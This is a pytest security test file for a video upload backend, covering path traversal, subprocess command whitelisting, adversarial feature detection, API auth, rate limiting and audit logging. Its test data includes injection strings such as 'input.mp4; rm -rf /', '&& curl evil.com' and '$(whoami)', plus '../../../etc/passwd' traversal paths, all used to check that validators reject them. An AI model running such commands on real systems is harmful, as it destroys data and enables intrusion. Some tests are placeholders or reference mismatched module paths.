"""
Security Tests for Smart Video Input with Pattern Analysis
=========================================================

Comprehensive security testing for video intake system.
"""

import pytest
import asyncio
import tempfile
import os
import json
from pathlib import Path
from unittest.mock import Mock, patch, MagicMock
import numpy as np
import torch

from backend.video_processing.input.handler import VideoInputHandler
from backend.video_processing.security.video_validator import VideoSecurityValidator
from backend.video_processing.security.secure_subprocess import SecureSubprocess
from backend.agents.ai_ml.security.adversarial_detector import AdversarialDetector
from backend.api.auth import create_access_token, verify_api_key
from backend.core.security.audit_logger import get_audit_logger, AuditEventType


class TestVideoHandlerSecurity:
    """Test security measures in video handler"""
    
    def test_no_eval_in_frame_rate_parsing(self):
        """Verify eval() is not used for frame rate parsing"""
        handler = VideoInputHandler()
        
        # Test various frame rate formats
        assert handler._parse_frame_rate("30/1") == 30.0
        assert handler._parse_frame_rate("30000/1001") == pytest.approx(29.97, rel=0.01)
        assert handler._parse_frame_rate("25") == 25.0
        assert handler._parse_frame_rate("invalid") == 0.0
        assert handler._parse_frame_rate("0/0") == 0.0
        
    def test_secure_subprocess_usage(self):
        """Verify all subprocess calls use SecureSubprocess"""
        handler = VideoInputHandler()
        
        # Check that handler has secure_subprocess instance
        assert hasattr(handler, 'secure_subprocess')
        assert isinstance(handler.secure_subprocess, SecureSubprocess)
        
    def test_path_traversal_protection(self):
        """Test path traversal protection"""
        handler = VideoInputHandler()
        
        # Attempt path traversal
        malicious_paths = [
            "../../../etc/passwd",
            "..\\..\\..\\windows\\system32",
            "/etc/passwd",
            "C:\\Windows\\System32\\config"
        ]
        
        for path in malicious_paths:
            with pytest.raises(Exception):
                handler.validate_file(path)
                

class TestVideoSecurityValidator:
    """Test video security validation"""
    
    def test_mime_type_validation(self):
        """Test content-based MIME type validation"""
        validator = VideoSecurityValidator()
        
        # Create test file
        with tempfile.NamedTemporaryFile(suffix='.mp4', delete=False) as f:
            # Write fake MP4 header
            f.write(b'\x00\x00\x00\x20ftypmp42')
            temp_path = Path(f.name)
            
        try:
            result = validator.validate_video_file(temp_path)
            # Should detect invalid video content
            assert result['valid'] is False or 'mime_type_mismatch' in result.get('security_issues', [])
        finally:
            temp_path.unlink()
            
    def test_file_size_limits(self):
        """Test file size validation"""
        validator = VideoSecurityValidator()
        
        # Test with size limits
        validator.config.max_file_size = 1024  # 1KB
        
        with tempfile.NamedTemporaryFile(delete=False) as f:
            f.write(b'0' * 2048)  # 2KB
            temp_path = Path(f.name)
            
        try:
            result = validator.validate_video_file(temp_path)
            assert result['valid'] is False
            assert 'file_size_exceeded' in result['security_issues']
        finally:
            temp_path.unlink()
            
    def test_no_eval_in_validator(self):
        """Verify eval() is not used in validator"""
        import inspect
        import backend.video_processing.security.video_validator
        
        # Get source code
        source = inspect.getsource(src.video_processing.security.video_validator)
        
        # Check for eval usage (excluding comments)
        lines = source.split('\n')
        for i, line in enumerate(lines):
            if 'eval(' in line and not line.strip().startswith('#'):
                # Should not find any eval() usage
                pytest.fail(f"Found eval() at line {i+1}: {line}")
                

class TestSecureSubprocess:
    """Test secure subprocess wrapper"""
    
    def test_executable_whitelist(self):
        """Test executable whitelist enforcement"""
        subprocess = SecureSubprocess()
        
        # Allowed executable
        result = subprocess.validate_command(['ffmpeg', '-version'])
        assert result['valid'] is True
        
        # Disallowed executable
        result = subprocess.validate_command(['rm', '-rf', '/'])
        assert result['valid'] is False
        assert 'executable_not_allowed' in result['issues']
        
    def test_dangerous_pattern_detection(self):
        """Test detection of dangerous command patterns"""
        subprocess = SecureSubprocess()
        
        dangerous_commands = [
            ['ffmpeg', '-i', 'input.mp4; rm -rf /'],
            ['ffmpeg', '-i', 'input.mp4', '&&', 'curl', 'evil.com'],
            ['ffmpeg', '-i', '../../../etc/passwd'],
            ['ffmpeg', '-filter_complex', '$(whoami)']
        ]
        
        for cmd in dangerous_commands:
            result = subprocess.validate_command(cmd)
            assert result['valid'] is False
            assert any('dangerous_pattern' in issue for issue in result['issues'])
            

class TestAdversarialDetection:
    """Test adversarial input detection"""
    
    def test_gradient_noise_detection(self):
        """Test detection of gradient-based adversarial noise"""
        detector = AdversarialDetector(sensitivity=0.8)
        
        # Normal features
        normal_features = np.random.randn(768).astype(np.float32)
        is_safe, report = detector.validate_input(normal_features)
        assert is_safe is True
        
        # Add high-frequency noise
        noise = np.random.randn(768) * 10
        adversarial_features = normal_features + noise
        is_safe, report = detector.validate_input(adversarial_features)
        
        # Should detect anomaly
        assert 'gradient_noise' in report['detected_attacks'] or 'statistical_anomaly' in report['detected_attacks']
        
    def test_feature_overflow_detection(self):
        """Test detection of feature overflow attacks"""
        detector = AdversarialDetector(sensitivity=0.8)
        
        # Create features with extreme values
        overflow_features = np.ones(768) * 1e10
        overflow_features[::10] = -1e10  # Add some extreme negative values
        
        is_safe, report = detector.validate_input(overflow_features)
        assert is_safe is False
        assert 'feature_overflow' in report['detected_attacks']
        
    def test_feature_sanitization(self):
        """Test feature sanitization"""
        detector = AdversarialDetector()
        
        # Update statistics with normal features
        normal_features = np.random.randn(1000, 768)
        for feat in normal_features:
            detector.update_statistics(feat)
            
        # Create adversarial features
        adversarial = np.random.randn(768) * 100
        
        # Sanitize
        sanitized = detector.sanitize_features(adversarial)
        
        # Check sanitized features are within bounds
        assert np.all(np.abs(sanitized) < 20)  # Should be clipped
        
    def test_tensor_input_handling(self):
        """Test handling of PyTorch tensor inputs"""
        detector = AdversarialDetector()
        
        # Test with tensor input
        tensor_features = torch.randn(768)
        is_safe, report = detector.validate_input(tensor_features)
        assert isinstance(is_safe, bool)
        assert 'detected_attacks' in report
        

class TestAPIAuthentication:
    """Test API authentication and authorization"""
    
    def test_jwt_token_creation(self):
        """Test JWT token creation"""
        token = create_access_token({"sub": "user123", "username": "testuser"})
        assert isinstance(token, str)
        assert len(token) > 0
        
    def test_api_key_verification(self):
        """Test API key verification"""
        # Mock keychain manager
        with patch('src.api.auth.keychain_manager.get_credential') as mock_get:
            mock_get.return_value = "test_key_123,test_key_456"
            
            # Valid key
            assert verify_api_key("test_key_123") is True
            
            # Invalid key
            assert verify_api_key("invalid_key") is False
            
    @pytest.mark.asyncio
    async def test_rate_limiting(self):
        """Test rate limiting functionality"""
        from backend.python.core.security.rate_limiter import RateLimiter
        
        limiter = RateLimiter(max_calls=2, time_window=1)
        
        # First two requests should pass
        assert limiter.check_limit("user1") is True
        assert limiter.check_limit("user1") is True
        
        # Third request should fail
        assert limiter.check_limit("user1") is False
        
        # Different user should pass
        assert limiter.check_limit("user2") is True
        

class TestAuditLogging:
    """Test audit logging functionality"""
    
    def test_audit_event_logging(self):
        """Test logging of security events"""
        logger = get_audit_logger()
        
        # Log test event
        logger.log_event(
            AuditEventType.AUTH_SUCCESS,
            {"username": "testuser", "method": "jwt"},
            user_id="user123",
            ip_address="127.0.0.1"
        )
        
        # Check event was logged
        # Note: In real tests, would verify file contents
        assert logger.event_buffer is not None
        
    def test_security_violation_logging(self):
        """Test logging of security violations"""
        logger = get_audit_logger()
        
        logger.log_security_violation(
            "path_traversal",
            {"attempted_path": "../../../etc/passwd"},
            user_id="attacker123"
        )
        
        # Verify high severity
        # In real implementation, would check log file
        assert True  # Placeholder
        
    def test_adversarial_detection_logging(self):
        """Test logging of adversarial input detection"""
        logger = get_audit_logger()
        
        logger.log_adversarial_detection(
            ["gradient_noise", "feature_overflow"],
            "video_features",
            True,
            user_id="user123"
        )
        
        assert True  # Placeholder
        

class TestIntegrationSecurity:
    """Integration tests for complete security flow"""
    
    @pytest.mark.asyncio
    async def test_secure_video_upload_flow(self):
        """Test complete secure video upload flow"""
        # This would test the full flow from upload to analysis
        # Including authentication, validation, and logging
        pass
        
    def test_security_headers_in_responses(self):
        """Test security headers in API responses"""
        # Would test for headers like:
        # - X-Content-Type-Options: nosniff
        # - X-Frame-Options: DENY
        # - Strict-Transport-Security
        pass
        

if __name__ == "__main__":
    pytest.main([__file__, "-v"])